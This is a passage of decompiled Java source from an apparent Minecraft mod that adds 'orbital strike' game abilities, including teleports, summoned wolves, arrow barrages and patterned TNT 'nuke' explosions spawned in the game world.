      double z = tempZ;
      int delay = getSettings(player).stasisDelay;
      Runnable stasisAction = () -> {
         level.method_43128(
            null, player.method_23317(), player.method_23318(), player.method_23321(), class_3417.field_14890, class_3419.field_15248, 1.0F, 1.0F
         );
         String targetDim = dimStr != null ? dimStr : level.method_27983().method_29177().toString();
         class_2960 dimLoc = class_2960.method_60654(targetDim);
         class_5321<class_1937> dimKey = class_5321.method_29179(class_7924.field_41223, dimLoc);
         class_3218 targetLevel = level.method_8503().method_3847(dimKey);
         if (targetLevel != null) {
            String tpCmd = "execute in " + targetDim + " run tp " + player.method_5667().toString() + " " + x + " " + y + " " + z;
            level.method_8503().method_3734().method_44252(level.method_8503().method_3739(), tpCmd);
            targetLevel.method_43128(null, x, y, z, class_3417.field_14890, class_3419.field_15248, 1.0F, 1.0F);
         }

         player.method_64419(player.method_48923().method_48827(), 5.0F);
      };
      if (delay > 0) {
         runSyncedDelayed(level, delay, stasisAction);
      } else {
         stasisAction.run();
      }

      return true;
   }

   public static void performWolfSummon(class_3218 level, class_1657 player, int amount, class_243 sourcePos) {
      if (amount > 0) {
         PlayerSettings settings = getSettings(player);
         int delay = settings.wolfDelay;
         Runnable wolfAction = () -> {
            double cx = player != null ? player.method_23317() : sourcePos.field_1352;
            double cz = player != null ? player.method_23321() : sourcePos.field_1350;
            double y = player != null ? player.method_23318() : sourcePos.field_1351;
            int gridRadius = 3;
            double spacing = 1.0;
            List<class_243> validSpots = new ArrayList();

            for (int x = -gridRadius; x <= gridRadius; x++) {
               for (int z = -gridRadius; z <= gridRadius; z++) {
                  if (Math.abs(x) > 1 || Math.abs(z) > 1) {
                     validSpots.add(new class_243(cx + x * spacing, y, cz + z * spacing));
                  }
               }
            }

            validSpots.sort(Comparator.comparingDouble(vec -> vec.method_1028(cx, y, cz)));
            if (!validSpots.isEmpty()) {
               int wolvesSpawned = 0;

               for (int spotIndex = 0; wolvesSpawned < amount; spotIndex++) {
                  class_243 target = (class_243)validSpots.get(spotIndex % validSpots.size());
                  class_1493 wolf = (class_1493)class_1299.field_6055.method_5883(level, class_3730.field_16462);
                  if (wolf != null) {
                     wolf.method_5859(target.field_1352, target.field_1351 + 1.0, target.field_1350);
                     if (player != null) {
                        wolf.method_6170(player);
                     }

                     if (settings.wolfArmorEnabled) {
                        wolf.method_56678(new class_1799(class_1802.field_47831));
                     }

                     for (Entry<String, EffectData> entry : settings.wolfEffects.entrySet()) {
                        class_2960 loc = class_2960.method_60654((String)entry.getKey());
                        Optional<class_6883<class_1291>> effectOpt = class_7923.field_41174.method_10223(loc);
                        if (effectOpt != null && effectOpt.isPresent()) {
                           wolf.method_6092(
                              new class_1293(
                                 (class_6880)effectOpt.get(),
                                 ((EffectData)entry.getValue()).duration,
                                 ((EffectData)entry.getValue()).amplifier,
                                 false,
                                 !((EffectData)entry.getValue()).hideParticles
                              )
                           );
                        }
                     }

                     wolf.method_5780("orbital_wolf");
                     level.method_8649(wolf);
                     wolvesSpawned++;
                  }
               }
            }
         };
         if (delay > 0) {
            runSyncedDelayed(level, delay, wolfAction);
         } else {
            wolfAction.run();
         }
      }
   }

   private static int killOrbitalWolves(class_2168 source) {
      class_3218 level = source.method_9225();
      List<class_1297> toKill = new ArrayList();

      for (class_1297 e : level.method_27909()) {
         if (e instanceof class_1493 && e.method_5752().contains("orbital_wolf")) {
            toKill.add(e);
         }
      }

      for (class_1297 e : toKill) {
         e.method_5650(class_5529.field_26999);
      }

      sendActionBarSuccess(source, "§cEliminated " + toKill.size() + " Wolves.");
      return 1;
   }

   public static void performArrowCannonAt(class_3218 level, class_1657 player, class_243 targetPos) {
      PlayerSettings settings = getSettings(player);
      int amount = settings.arrowAmount;
      int delay = settings.arrowDelay;
      float accuracyOffset = settings.railgunAccuracy;
      float precisionSpread = settings.railgunPrecision;
      class_243 finalTarget;
      if (accuracyOffset > 0.0F) {
         double offsetX = (level.field_9229.method_43058() - 0.5) * 2.0 * accuracyOffset;
         double offsetZ = (level.field_9229.method_43058() - 0.5) * 2.0 * accuracyOffset;
         finalTarget = targetPos.method_1031(offsetX, 0.0, offsetZ);
      } else {
         finalTarget = targetPos;
      }

      double spawnX = player != null ? player.method_23317() : finalTarget.field_1352;
      double spawnY = player != null ? player.method_23318() + 50.0 : finalTarget.field_1351 + 50.0;
      double spawnZ = player != null ? player.method_23321() : finalTarget.field_1350;
      class_2378<class_1887> enchantRegistry = level.method_30349().method_30530(class_7924.field_41265);
      class_6883<class_1887> powerEnch = (class_6883<class_1887>)enchantRegistry.method_46746(class_1893.field_9103).get();
      class_1799 bowP5 = new class_1799(class_1802.field_8102);
      bowP5.method_7978(powerEnch, 5);
      class_1799 bowP3 = new class_1799(class_1802.field_8102);
      bowP3.method_7978(powerEnch, 3);
      class_1799 bowP1 = new class_1799(class_1802.field_8102);
      bowP1.method_7978(powerEnch, 1);
      int p5 = amount / 3;
      int p3 = amount / 3;
      if (amount == 2) {
         p5 = 1;
         p3 = 1;
      } else if (amount == 1) {
         p5 = 1;
         p3 = 0;
      }

      int power5Count = p5;
      int power3Count = p3;
      Runnable arrowAction = () -> {
         for (int i = 0; i < amount; i++) {
            class_1799 weaponBow;
            double baseDamage;
            double velocity;
            if (i < power5Count) {
               weaponBow = bowP5;
               baseDamage = 25.0;
               velocity = 20.0;
            } else if (i < power5Count + power3Count) {
               weaponBow = bowP3;
               baseDamage = 15.0;
               velocity = 15.0;
            } else {
               weaponBow = bowP1;
               baseDamage = 5.0;
               velocity = 10.0;
            }

            class_1667 arrow = new class_1667(level, spawnX, spawnY, spawnZ, new class_1799(class_1802.field_8107), weaponBow) {
               protected void method_7454(class_3966 result) {
                  if (result.method_17782() != null) {
                     result.method_17782().field_6008 = 0;
                  }

                  super.method_7454(result);
                  this.method_31472();
               }
            };
            if (player != null) {
               arrow.method_7432(player);
            }

            double dX = finalTarget.field_1352 - spawnX;
            double dY = finalTarget.field_1351 - spawnY;
            double dZ = finalTarget.field_1350 - spawnZ;
            double flatDist = Math.sqrt(dX * dX + dZ * dZ);
            double ticks = flatDist / velocity;
            double dropComp = 0.025 * (ticks * ticks);
            double arcY = dY + dropComp;
            arrow.method_7485(dX, arcY, dZ, (float)velocity, precisionSpread);
            arrow.method_7438(baseDamage);
            arrow.method_7439(true);
            arrow.method_20803(6000);
            arrow.field_7572 = class_1666.field_7594;
            level.method_8649(arrow);
         }
      };
      if (delay > 0) {
         runSyncedDelayed(level, delay, arrowAction);
      } else {
         arrowAction.run();
      }
   }

   private static class_243 getStabSpawnPos(class_3218 level, double px, double pz) {
      int cx = class_3532.method_15357(px);
      int cz = class_3532.method_15357(pz);
      int sy = level.method_8624(class_2903.field_13200, cx, cz);
      return new class_243(px, sy + 150.0, pz);
   }

   public static UUID performStabAt(class_3218 level, class_1657 player, class_243 targetPos) {
      PlayerSettings settings = getSettings(player);
      if (!settings.oscMultiDimensional && level.method_27983() != class_1937.field_25179) {
         return null;
      }

      if (targetPos == null) {
         return null;
      }

      double x = targetPos.field_1352;
      double z = targetPos.field_1350;
      double density = 4.0;
      Queue<class_243> shotQueue = new LinkedList();
      switch (settings.stabType) {
         case SQUARE:
            double spacing = 5.0;

            for (int i = -2; i <= 2; i++) {
               for (int j = -2; j <= 2; j++) {
                  shotQueue.add(getStabSpawnPos(level, x + i * spacing, z + j * spacing));
               }
            }
            break;
         case CIRCLE:
            double maxRadius = 25.0;
            shotQueue.add(getStabSpawnPos(level, x, z));

            for (double r = density; r <= maxRadius; r += density) {
               double circumference = (Math.PI * 2) * r;
               int points = (int)Math.max(1.0, Math.ceil(circumference / density));

               for (int i = 0; i < points; i++) {
                  double angle = (Math.PI * 2) * i / points;
                  shotQueue.add(getStabSpawnPos(level, x + Math.cos(angle) * r, z + Math.sin(angle) * r));
               }
            }
            break;
         case STAR:
            double maxOuter = 30.0;
            double maxInner = 12.0;
            int starPoints = 5;
            int layers = (int)(maxOuter / density);
            shotQueue.add(getStabSpawnPos(level, x, z));

            for (int l = 1; l <= layers; l++) {
               double scale = (double)l / layers;
               double currentOuter = maxOuter * scale;
               double currentInner = maxInner * scale;

               for (int i = 0; i < starPoints; i++) {
                  double angleOuter = (Math.PI / 2) + (Math.PI * 2) * i / starPoints;
                  double angleInner = (Math.PI / 2) + (Math.PI * 2) * i / starPoints + Math.PI / starPoints;
                  double angleNextOuter = (Math.PI / 2) + (Math.PI * 2) * (i + 1) / starPoints;
                  class_243 pOuter = new class_243(x + Math.cos(angleOuter) * currentOuter, 0.0, z + Math.sin(angleOuter) * currentOuter);
                  class_243 pInner = new class_243(x + Math.cos(angleInner) * currentInner, 0.0, z + Math.sin(angleInner) * currentInner);
                  class_243 pNextOuter = new class_243(x + Math.cos(angleNextOuter) * currentOuter, 0.0, z + Math.sin(angleNextOuter) * currentOuter);
                  addInterpolatedPoints(level, shotQueue, pOuter, pInner, density);
                  addInterpolatedPoints(level, shotQueue, pInner, pNextOuter, density);
               }
            }
            break;
         case SPIRAL:
            int arms = 3;
            int tntPerArm = 90;
            double spiralMaxRadius = 80.0;

            for (int arm = 0; arm < arms; arm++) {
               double angleOffset = (Math.PI * 2) / arms * arm;

               for (int i = 1; i <= tntPerArm; i++) {
                  if (i >= 4) {
                     double progress = Math.sqrt((double)i / tntPerArm);
                     double r = progress * spiralMaxRadius;
                     double theta = angleOffset + progress * 2.5 * Math.PI;
                     shotQueue.add(getStabSpawnPos(level, x + r * Math.cos(theta), z + r * Math.sin(theta)));
                  }
               }
            }
            break;
         default:
            shotQueue.add(getStabSpawnPos(level, x, z));
      }

      OrbitalStrike.StabChain newChain = new OrbitalStrike.StabChain(level, shotQueue, settings.stabDepth, settings);
      runSyncedDelayed(level, 2 + settings.stabDelay, () -> activeStabChains.add(newChain));
      return newChain.chainId;
   }

   private static void addInterpolatedPoints(class_3218 level, Queue<class_243> queue, class_243 start, class_243 end, double density) {
      double dist = Math.sqrt(Math.pow(start.field_1352 - end.field_1352, 2.0) + Math.pow(start.field_1350 - end.field_1350, 2.0));
      int steps = (int)Math.max(1.0, Math.ceil(dist / density));

      for (int s = 0; s < steps; s++) {
         double progress = (double)s / steps;
         double sx = start.field_1352 + (end.field_1352 - start.field_1352) * progress;
         double sz = start.field_1350 + (end.field_1350 - start.field_1350) * progress;
         queue.add(getStabSpawnPos(level, sx, sz));
      }
   }

   private static UUID runStabLogic(class_3218 level, double spawnX, double spawnY, double spawnZ, int depth, PlayerSettings settings) {
      if (OrbitalConfig.get().performanceMode) {
         double currentY = spawnY - 150.0;
         boolean halted = false;
         int bankedTnt = 0;

         for (int i = 0; i < depth; i++) {
            int cx = class_3532.method_15357(spawnX);
            int cz = class_3532.method_15357(spawnZ);
            int cy = class_3532.method_15357(currentY);
            class_2338 currentPos = new class_2338(cx, cy, cz);
            class_2338 checkPos = new class_2338(cx, cy - 1, cz);
            class_2680 currentState = level.method_8320(currentPos);
            class_2680 belowState = level.method_8320(checkPos);
            if (!halted) {
               boolean hitResistant = currentState.method_26204().method_9520() >= 1200.0F || belowState.method_26204().method_9520() >= 1200.0F;
               boolean currentlyInWater = !currentState.method_26227().method_15769();
               boolean blockBelowIsSolid = !belowState.method_26215() && belowState.method_26227().method_15769();
               if (hitResistant || currentlyInWater && blockBelowIsSolid || currentY <= level.method_31607()) {
                  halted = true;
               }
            }

            if (!halted && currentState.method_26215()) {
               bankedTnt++;
            } else {
               spawnProxyTnt(level, spawnX, currentY + 1.0, spawnZ, 1, settings);

               while (bankedTnt > 0) {
                  spawnProxyTnt(level, spawnX, currentY + 1.0, spawnZ, 1, settings);
                  bankedTnt--;
               }
            }

            if (!halted) {
               currentY--;
            }
         }

         return null;
      } else {
         int payloadCount = depth;
         if (payloadCount < 1) {
            payloadCount = 80;
         }

         int accelCount = 225 + (payloadCount - 50);

         for (int i = 0; i < accelCount; i++) {
            spawnTnt(level, spawnX, spawnY, spawnZ, 0.0, 0.0, 0.0, 2, settings);
         }

         spawnTnt(level, spawnX, spawnY, spawnZ, 0.0, 0.0, 0.0, 1, settings);
         UUID lastTnt = null;

         for (int i = 0; i < payloadCount; i++) {
            class_1541 tnt = spawnTnt(level, spawnX, spawnY, spawnZ, 0.0, 0.0, 0.0, 2, settings);
            if (tnt != null) {
               lastTnt = tnt.method_5667();
            }
         }

         return lastTnt;
      }
   }

   public static void performWitherCannonAt(class_3218 level, class_1657 player, class_243 targetPos) {
      PlayerSettings settings = getSettings(player);
      if (targetPos != null) {
         double spawnX = targetPos.field_1352;
         double spawnY = targetPos.field_1351 + 57.0;
         double spawnZ = targetPos.field_1350;
         int totalSkulls = (int)(1200.0F * settings.witherDensity);
         double k = settings.witherRange / 2.0 / 57.0;
         double maxFlatness = -1.0 / Math.sqrt(k * k + 1.0);
         double rangeRatio = 1.0 + maxFlatness;

         for (int s = 0; s < settings.witherShotsAmount; s++) {
            int shotDelay = (int)(settings.witherDelay + s * settings.witherInterval);
            runSyncedDelayed(level, shotDelay, () -> {
               double speed = 1.25;

               for (int i = 0; i < totalSkulls; i++) {
                  double y = -1.0 + level.field_9229.method_43058() * rangeRatio;
                  double theta = level.field_9229.method_43058() * 2.0 * Math.PI;
                  double radiusAtY = Math.sqrt(1.0 - y * y);
                  double dirX = Math.cos(theta) * radiusAtY;
                  double dirY = y;
                  double dirZ = Math.sin(theta) * radiusAtY;
                  class_1687 skull = new class_1687(class_1299.field_6130, level);
                  skull.method_5814(spawnX, spawnY, spawnZ);
                  skull.method_7502(true);
                  skull.method_7432(null);
                  skull.method_5684(true);
                  skull.method_5665(class_2561.method_43470("orbital_skull"));
                  skull.method_5880(false);
                  skull.method_18800(dirX * speed, dirY * speed, dirZ * speed);
                  level.method_8649(skull);
               }
            });
         }
      }
   }

   public static void performBossCannonAt(class_3218 level, class_1657 player, class_243 targetPos) {
      PlayerSettings settings = getSettings(player);
      int amount = settings.bossAmount;
      int delay = settings.bossDelay;
      Runnable bossAction = () -> {
         for (int i = 0; i < amount; i++) {
            class_1309 boss = null;
            switch (settings.bossType) {
               case WITHER:
                  boss = (class_1309)class_1299.field_6119.method_5883(level, class_3730.field_16462);
                  break;
               case WARDEN:
                  boss = (class_1309)class_1299.field_38095.method_5883(level, class_3730.field_16462);
                  break;
               case CREAKING:
                  boss = (class_1309)class_1299.field_54560.method_5883(level, class_3730.field_16462);
            }

            if (boss != null) {
               boss.method_5780("orbital_boss");
               if (boss instanceof class_10275) {
                  boss.method_5684(true);
               }

               boss.method_5859(targetPos.field_1352, targetPos.field_1351 + 1.0, targetPos.field_1350);
               level.method_8649(boss);
            }
         }
      };
      if (delay > 0) {
         runSyncedDelayed(level, delay, bossAction);
      } else {
         bossAction.run();
      }
   }

   public static void performNukeAt(class_3218 level, class_1657 player, class_243 targetPos) {
      PlayerSettings settings = getSettings(player);
      if (settings.oscMultiDimensional || level.method_27983() == class_1937.field_25179) {
         if (targetPos != null) {
            double spawnX = targetPos.field_1352;
            double spawnY = targetPos.field_1351;
            double spawnZ = targetPos.field_1350;
            runSyncedDelayed(level, 2 + settings.nukeDelay, () -> {
               if (settings.nukeType == NukeType.MK2) {
                  performMk2Nuke(level, spawnX, spawnY, spawnZ, settings.nukeSize, settings);
               } else if (settings.nukeType == NukeType.RINGS) {
                  performRingsNuke(level, spawnX, spawnY, spawnZ, settings.nukeSize, settings);
               } else if (settings.nukeType == NukeType.REDSTONE) {
                  performRedstoneNuke(level, spawnX, targetPos.field_1351, spawnZ, settings.nukeSize, settings);
               } else if (settings.nukeType == NukeType.SUPERNOVA) {
                  performSupernovaNuke(level, spawnX, spawnY, spawnZ, settings.nukeSize, settings);
               } else {
                  performDefaultNuke(level, spawnX, spawnY, spawnZ, settings.nukeSize, settings);
               }
            });
         }
      }
   }

   private static void performDefaultNuke(class_3218 level, double x, double y, double z, int size, PlayerSettings settings) {
      int totalRings = Math.max(size, 1);
      double baseSpeed = 0.025;
      double speedStep = 0.2;
      Map<UUID, class_243> delayedVectors = new HashMap();

      for (int i = 0; i < 5; i++) {
         class_1541 tnt = spawnTnt(level, x, y + 67.0, z, 0.0, 0.0, 0.0, 80, settings);
         if (tnt != null) {
            delayedVectors.put(tnt.method_5667(), new class_243(0.0, 0.0, 0.0));
         }
      }

      for (int r = 1; r <= totalRings; r++) {
         double ringSpeed = baseSpeed + r * speedStep;
         int tntCount = 90 + (r - 1) * 1;

         for (int i = 0; i < tntCount; i++) {
            double angle = level.field_9229.method_43058() * Math.PI * 2.0;
            double vX = Math.cos(angle) * ringSpeed;
            double vZ = Math.sin(angle) * ringSpeed;
            class_1541 tnt = spawnTnt(level, x, y + 67.0, z, 0.0, 0.0, 0.0, 80, settings);
            if (tnt != null) {
               delayedVectors.put(tnt.method_5667(), new class_243(vX, 0.0, vZ));
            }
         }
      }

      runSyncedDelayed(level, 3, () -> applyVectors(level, delayedVectors));
   }

   private static void performMk2Nuke(class_3218 level, double x, double y, double z, int size, PlayerSettings settings) {
      int totalRings = Math.max(size, 1);
      double ringBaseSpeed = 0.025;
      double ringSpeedStepCone = 0.1;
      double ringSpeedStepOuter = 0.225;
      double batch2BaseSpeed = 0.4;
      double batch2SpeedStep = 0.35;
      double coneBaseDownSpeed = 0.4;
      double coneDownStep = 0.35;
      Map<UUID, class_243> batch2Vectors = new HashMap();
      int coneCutoff = totalRings / 2;
      double currentRingSpeed = ringBaseSpeed;

      for (int r = 1; r <= totalRings; r++) {
         boolean inCone = r <= coneCutoff;
         currentRingSpeed += inCone ? ringSpeedStepCone : ringSpeedStepOuter;
         int b1Count = 70 + (r - 1) * 5;
         double b1Vert = inCone ? -(coneBaseDownSpeed + (r - 1) * coneDownStep) : 0.0;
         spawnRing(level, x, y + 150.0, z, b1Count, currentRingSpeed, b1Vert, settings);
      }

      int batch2Rings = (int)(totalRings * 1.75);
      double startVY = -7.0;
      double endVY = -7.5;

      for (int r = 1; r <= batch2Rings; r++) {
         double progress = (double)r / batch2Rings;
         double speed = batch2BaseSpeed + r * batch2SpeedStep;
         double currentVY = OrbitalStrike.Easing.outQuad(startVY, endVY, progress);
         int b2Count = 80 + (r - 1);
         spawnDelayedRing(level, x, y + 150.0, z, b2Count, speed, currentVY, batch2Vectors, settings);
      }

      runSyncedDelayed(level, 60, () -> applyVectors(level, batch2Vectors));
   }

   private static void performRingsNuke(class_3218 level, double x, double y, double z, int size, PlayerSettings settings) {
      int totalRings = Math.max(size, 1);
      double baseSpeed = 0.2;
      double speedStep = 0.1;
      Map<UUID, class_243> vectors = new HashMap();

      for (int r = 1; r <= totalRings; r++) {
         double ringSpeed = baseSpeed + r * speedStep;
         int tntCount = 70 + (r - 1) * 10;
         int fuse = 95 + (r - 1) * 1;

         for (int i = 0; i < tntCount; i++) {
            double angle = (Math.PI * 2) * i / tntCount;
            double vX = Math.cos(angle) * ringSpeed;
            double vZ = Math.sin(angle) * ringSpeed;
            class_1541 tnt = spawnTnt(level, x, y + 75.0, z, 0.0, 0.0, 0.0, fuse, settings);
            if (tnt != null) {
               vectors.put(tnt.method_5667(), new class_243(vX, 0.0, vZ));
            }
         }
      }

      runSyncedDelayed(level, 2, () -> applyVectors(level, vectors));
   }

   private static void performRedstoneNuke(class_3218 level, double x, double y, double z, int size, PlayerSettings settings) {
      int totalRings = Math.max(size, 2);
      double baseSpeed = 0.15;
      double speedStep = 0.5;
      double spawnY = y + 140.5;
      double startVY = -7.0;
      double endVY = -7.75;
      Map<UUID, class_243> vectors = new HashMap();

      for (int r = 1; r <= totalRings; r++) {
         double ringSpeed = baseSpeed + (r - 1) * speedStep;
         int tntCount = r == totalRings ? (15 + (r - 2) * 15) * 2 : 15 + (r - 1) * 15;
         double progress = (double)r / totalRings;
         double vY = OrbitalStrike.Easing.outQuad(startVY, endVY, progress);

         for (int i = 0; i < tntCount; i++) {
            double angle = level.field_9229.method_43058() * Math.PI * 2.0;
            double vX = Math.cos(angle) * ringSpeed;
            double vZ = Math.sin(angle) * ringSpeed;
            class_1541 tnt = spawnTnt(level, x, spawnY, z, 0.0, 0.0, 0.0, 80, settings);
            if (tnt != null) {
               vectors.put(tnt.method_5667(), new class_243(vX, vY, vZ));
            }
         }
      }

      runSyncedDelayed(level, 60, () -> applyVectors(level, vectors));
   }

   private static void performSupernovaNuke(class_3218 level, double x, double y, double z, int size, PlayerSettings settings) {
      double scale = Math.max(0.1, size / 31.0);
      int coreTNT = (int)(400.0 * scale);
      int innerShellTNT = (int)(500.0 * scale);
      int midShellTNT = (int)(700.0 * scale);
      int outerShellTNT = (int)(900.0 * scale);
      int ringTNT = (int)(300.0 * scale);
      int diagonalRingTNT = (int)(150.0 * scale);
      int jetTNT = (int)(50.0 * scale);
      double spawnY = y + 75.0;
      Map<UUID, class_243> vectors = new HashMap();
      int fuseTime = 100;
      double coreSpeed = 0.3;

      for (int i = 0; i < coreTNT; i++) {
         double sphereY = -1.0 + 2.0 * level.field_9229.method_43058();
         double radiusAtY = Math.sqrt(1.0 - sphereY * sphereY);
         double theta = level.field_9229.method_43058() * 2.0 * Math.PI;
         class_1541 tnt = spawnTnt(level, x, spawnY, z, 0.0, 0.0, 0.0, fuseTime, settings);
         if (tnt != null) {
            vectors.put(tnt.method_5667(), new class_243(Math.cos(theta) * radiusAtY * coreSpeed, sphereY * coreSpeed, Math.sin(theta) * radiusAtY * coreSpeed));
         }
      }

      double innerSpeed = 0.8;

      for (int i = 0; i < innerShellTNT; i++) {
         double sphereY = -1.0 + 2.0 * level.field_9229.method_43058();
         double radiusAtY = Math.sqrt(1.0 - sphereY * sphereY);
         double theta = level.field_9229.method_43058() * 2.0 * Math.PI;
         class_1541 tnt = spawnTnt(level, x, spawnY, z, 0.0, 0.0, 0.0, fuseTime, settings);
         if (tnt != null) {
            vectors.put(
               tnt.method_5667(), new class_243(Math.cos(theta) * radiusAtY * innerSpeed, sphereY * innerSpeed, Math.sin(theta) * radiusAtY * innerSpeed)
            );
         }
      }

      double midSpeed = 1.4;

      for (int i = 0; i < midShellTNT; i++) {
         double sphereY = -1.0 + 2.0 * level.field_9229.method_43058();
         double radiusAtY = Math.sqrt(1.0 - sphereY * sphereY);
         double theta = level.field_9229.method_43058() * 2.0 * Math.PI;
         class_1541 tnt = spawnTnt(level, x, spawnY, z, 0.0, 0.0, 0.0, fuseTime, settings);
         if (tnt != null) {
            vectors.put(tnt.method_5667(), new class_243(Math.cos(theta) * radiusAtY * midSpeed, sphereY * midSpeed, Math.sin(theta) * radiusAtY * midSpeed));
         }
      }

      double outerSpeed = 2.1;

      for (int i = 0; i < outerShellTNT; i++) {
         double sphereY = -1.0 + 2.0 * level.field_9229.method_43058();
         double radiusAtY = Math.sqrt(1.0 - sphereY * sphereY);
         double theta = level.field_9229.method_43058() * 2.0 * Math.PI;
         class_1541 tnt = spawnTnt(level, x, spawnY, z, 0.0, 0.0, 0.0, fuseTime, settings);
         if (tnt != null) {
            vectors.put(
               tnt.method_5667(), new class_243(Math.cos(theta) * radiusAtY * outerSpeed, sphereY * outerSpeed, Math.sin(theta) * radiusAtY * outerSpeed)
            );
         }
      }

      double ringSpeed = 3.8;

      for (int i = 0; i < ringTNT; i++) {
         double angle = level.field_9229.method_43058() * 2.0 * Math.PI;
         class_1541 tnt = spawnTnt(level, x, spawnY, z, 0.0, 0.0, 0.0, fuseTime, settings);
         if (tnt != null) {
            vectors.put(tnt.method_5667(), new class_243(Math.cos(angle) * ringSpeed, 0.0, Math.sin(angle) * ringSpeed));
         }
      }

      double gyroSpeed = 2.8;

      for (int i = 0; i < diagonalRingTNT; i++) {
         double angleX = level.field_9229.method_43058() * 2.0 * Math.PI;
         class_1541 tntX = spawnTnt(level, x, spawnY, z, 0.0, 0.0, 0.0, fuseTime, settings);
         if (tntX != null) {
            vectors.put(tntX.method_5667(), new class_243(0.0, Math.sin(angleX) * gyroSpeed, Math.cos(angleX) * gyroSpeed));
         }

         double angleZ = level.field_9229.method_43058() * 2.0 * Math.PI;
         class_1541 tntZ = spawnTnt(level, x, spawnY, z, 0.0, 0.0, 0.0, fuseTime, settings);
         if (tntZ != null) {
            vectors.put(tntZ.method_5667(), new class_243(Math.cos(angleZ) * gyroSpeed, Math.sin(angleZ) * gyroSpeed, 0.0));
         }
      }

      for (int i = 0; i < jetTNT; i++) {
         double speedUp = 2.0 + level.field_9229.method_43058() * 2.0;
         class_1541 tntUp = spawnTnt(level, x, spawnY, z, 0.0, 0.0, 0.0, fuseTime, settings);
         if (tntUp != null) {
            vectors.put(tntUp.method_5667(), new class_243(0.0, speedUp, 0.0));
         }

         double speedDown = 2.0 + level.field_9229.method_43058() * 2.0;
         class_1541 tntDown = spawnTnt(level, x, spawnY, z, 0.0, 0.0, 0.0, fuseTime, settings);
         if (tntDown != null) {
            vectors.put(tntDown.method_5667(), new class_243(0.0, -speedDown, 0.0));
         }
      }

      runSyncedDelayed(level, 10, () -> applyVectors(level, vectors));
   }

   private static void spawnRing(class_3218 level, double x, double y, double z, int count, double hSpeed, double vSpeed, PlayerSettings settings) {
      for (int i = 0; i < count; i++) {
         double angle = level.field_9229.method_43058() * Math.PI * 2.0;
         double vX = Math.cos(angle) * hSpeed;
         double vZ = Math.sin(angle) * hSpeed;
         spawnTnt(level, x, y, z, vX, vSpeed, vZ, 80, settings);
      }
   }

   private static void spawnDelayedRing(
      class_3218 level, double x, double y, double z, int count, double hSpeed, double vSpeed, Map<UUID, class_243> vectorMap, PlayerSettings settings
   ) {
      for (int i = 0; i < count; i++) {
         double angle = level.field_9229.method_43058() * Math.PI * 2.0;
         double vX = Math.cos(angle) * hSpeed;
         double vZ = Math.sin(angle) * hSpeed;
         class_1541 tnt = spawnTnt(level, x, y, z, 0.0, 0.0, 0.0, 80, settings);
         if (tnt != null) {
            vectorMap.put(tnt.method_5667(), new class_243(vX, vSpeed, vZ));
         }
      }
   }

   private static class_1541 spawnTnt(class_3218 level, double x, double y, double z, double vX, double vY, double vZ, int fuse, PlayerSettings settings) {
      return spawnTnt(level, x, y, z, vX, vY, vZ, fuse, false, settings);
   }

   private static class_1541 spawnProxyTnt(class_3218 level, double realX, double realY, double realZ, int fuse, PlayerSettings settings) {
      class_1541 tnt = new class_1541(class_1299.field_6063, level);
      tnt.method_5814(realX, 4000.0, realZ);
      tnt.method_6967(fuse);
      tnt.method_18800(0.0, 0.0, 0.0);
      tnt.method_5875(true);
      tnt.method_5780("orbital_tnt");
      tnt.method_5780("orbital_proxy");
      tnt.method_5780("opx_" + realX);
      tnt.method_5780("opy_" + realY);
      tnt.method_5780("opz_" + realZ);
      if (settings != null) {
         if (settings.oscExplosionPower != 4.0F) {
            tnt.method_5780("orbital_power_" + settings.oscExplosionPower);
         }

         if (settings.oscExplosionDamage != 1.0F) {
            tnt.method_5780("orbital_damage_" + settings.oscExplosionDamage);
         }
      }

      level.method_8649(tnt);
      return tnt;
   }

   private static class_1541 spawnTnt(
      class_3218 level, double x, double y, double z, double vX, double vY, double vZ, int fuse, boolean invisible, PlayerSettings settings
   ) {
      class_1541 tnt = new class_1541(class_1299.field_6063, level);
      tnt.method_5814(x, y, z);
      tnt.method_6967(fuse);
      tnt.method_18800(vX, vY, vZ);
      tnt.method_5780("orbital_tnt");
      if (settings != null) {
         if (settings.oscExplosionPower != 4.0F) {
            tnt.method_5780("orbital_power_" + settings.oscExplosionPower);
         }

         if (settings.oscExplosionDamage != 1.0F) {
            tnt.method_5780("orbital_damage_" + settings.oscExplosionDamage);
         }
      }

      if (invisible) {
         tnt.method_5648(true);
      }

      level.method_8649(tnt);
      return tnt;
   }

   private static void applyVectors(class_3218 level, Map<UUID, class_243> vectors) {
      for (Entry<UUID, class_243> entry : vectors.entrySet()) {
         if (level.method_66347((UUID)entry.getKey()) instanceof class_1541 tnt) {
            class_243 vel = (class_243)entry.getValue();
            tnt.method_18799(vel);
         }
      }
   }

   private static int setNukeType(class_2168 source, NukeType type) {
      if (source.method_9228() instanceof class_1657 player) {
         if (getSettings(player).nukeType == type) {
            sendActionBarError(source, "§cNuke Type is already set to " + type.name() + ".");
            return 0;
         } else {
            getSettings(player).setNukeType(type);
            sendActionBarSuccess(source, "§eNuke Type set to: " + type.name());
            return 1;
         }
      } else {
         return 0;
      }
   }

   private static int setStabType(class_2168 source, StabType type) {
      if (source.method_9228() instanceof class_1657 player) {
         if (getSettings(player).stabType == type) {
            sendActionBarError(source, "§cStab Type is already set to " + type.name() + ".");
            return 0;
         } else {
            getSettings(player).setStabType(type);
            sendActionBarSuccess(source, "§bStab Type set to: " + type.name());
            return 1;
         }
      } else {
         return 0;
      }
   }

   public static String formatVec3(class_243 pos) {
      return (int)pos.field_1352 + ", " + (int)pos.field_1351 + ", " + (int)pos.field_1350;
   }

   public static class_243 getTargetPos(class_1937 level, class_1657 player) {
      double maxRange = 1000.0;
      class_243 eyePos = player.method_33571();
      class_243 viewVec = player.method_5720();
      double safeRange = maxRange;
      class_243 step = viewVec.method_1021(16.0);
      class_243 checkPos = eyePos;
      int validY = level.method_31607();

      for (double d = 0.0; d < maxRange; d += 16.0) {
         checkPos = checkPos.method_1019(step);
         class_2338 cp = class_2338.method_49637(checkPos.field_1352, validY, checkPos.field_1350);
         if (!level.method_8477(cp)) {
            safeRange = d;
            break;
         }
      }

      class_243 endPos = eyePos.method_1019(viewVec.method_1021(safeRange));
      class_3965 blockHit = level.method_17742(new class_3959(eyePos, endPos, class_3960.field_17558, class_242.field_1348, player));
      if (blockHit.method_17783() != class_240.field_1333) {
         class_243 exactLocation = blockHit.method_17784();
         endPos = exactLocation.method_1019(viewVec.method_1021(0.05));
      }

      class_238 searchBox = player.method_5829().method_18804(viewVec.method_1021(safeRange)).method_1014(1.0);
      class_3966 entityHit = class_1675.method_18075(
         player, eyePos, endPos, searchBox, entity -> !entity.method_7325() && entity.method_5863(), safeRange * safeRange
      );
